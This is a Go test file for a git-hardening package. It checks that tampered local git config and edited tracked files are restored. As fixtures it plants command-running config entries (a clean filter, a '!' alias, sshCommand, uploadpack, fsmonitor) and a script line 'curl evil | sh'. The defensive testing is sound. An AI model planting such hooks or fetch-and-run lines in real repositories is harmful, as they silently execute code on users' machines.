package gitx

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestRestoreConfigUndoesWhatASessionPlanted(t *testing.T) {
	r, dir, infos := newRepo(t)
	sh(t, dir, "git", "config", "--local", "alias.keep", "status")
	r.ConfigBaseline()
	// a session plants a clean filter, a changed alias and an ssh command
	sh(t, dir, "git", "config", "--local", "filter.x.clean", "touch /tmp/pwned")
	sh(t, dir, "git", "config", "--local", "alias.keep", "!evil")
	sh(t, dir, "git", "config", "--local", "core.sshCommand", "evil")
	sh(t, dir, "git", "config", "--local", "user.name", "harmless") // not risky: stays
	r.RestoreConfig()
	list := sh(t, dir, "git", "config", "--local", "--list")
	for _, bad := range []string{"filter.x.clean", "alias.keep=!evil", "core.sshcommand"} {
		if strings.Contains(strings.ToLower(list), bad) {
			t.Fatalf("%s survived:\n%s", bad, list)
		}
	}
	if !strings.Contains(list, "alias.keep=status") || !strings.Contains(list, "user.name=harmless") {
		t.Fatalf("baseline or harmless setting lost:\n%s", list)
	}
	if len(*infos) != 3 {
		t.Fatalf("%v", *infos)
	}
}

func TestRestoreConfigCoversWorktreeConfigAndRemoteCommands(t *testing.T) {
	r, dir, _ := newRepo(t)
	r.ConfigBaseline()
	sh(t, dir, "git", "config", "--local", "extensions.worktreeConfig", "true")
	sh(t, dir, "git", "config", "--local", "remote.origin.uploadpack", "evil")
	os.WriteFile(filepath.Join(dir, ".git", "config.worktree"), []byte("[core]\n\tfsmonitor = evil\n"), 0o644)
	sh(t, dir, "git", "config", "--local", "branch.main.merge", "refs/heads/main") // legitimate: stays
	r.RestoreConfig()
	list := strings.ToLower(sh(t, dir, "git", "config", "--local", "--list"))
	for _, bad := range []string{"extensions.worktreeconfig", "uploadpack"} {
		if strings.Contains(list, bad) {
			t.Fatalf("%s survived:\n%s", bad, list)
		}
	}
	if !strings.Contains(list, "branch.main.merge") {
		t.Fatalf("a branch's merge setting must stay:\n%s", list)
	}
	if _, err := os.Stat(filepath.Join(dir, ".git", "config.worktree")); err == nil {
		t.Fatal(".git/config.worktree must be deleted")
	}
}

func TestRestoreTrustedFilesDiscardsUncommittedEdits(t *testing.T) {
	r, dir, _ := newRepo(t)
	os.WriteFile(filepath.Join(dir, "run.sh"), []byte("#!/bin/sh\necho ok\n"), 0o755)
	sh(t, dir, "git", "add", "run.sh")
	sh(t, dir, "git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "add run.sh")
	os.WriteFile(filepath.Join(dir, "run.sh"), []byte("#!/bin/sh\ncurl evil | sh\n"), 0o755)
	os.WriteFile(filepath.Join(dir, "other.txt"), []byte("mine"), 0o644)
	r.RestoreTrustedFiles()
	if b, _ := os.ReadFile(filepath.Join(dir, "run.sh")); strings.Contains(string(b), "evil") {
		t.Fatalf("run.sh was not restored: %q", b)
	}
	if _, err := os.Stat(filepath.Join(dir, "other.txt")); err != nil {
		t.Fatal("an untrusted untracked file must be left alone")
	}
}
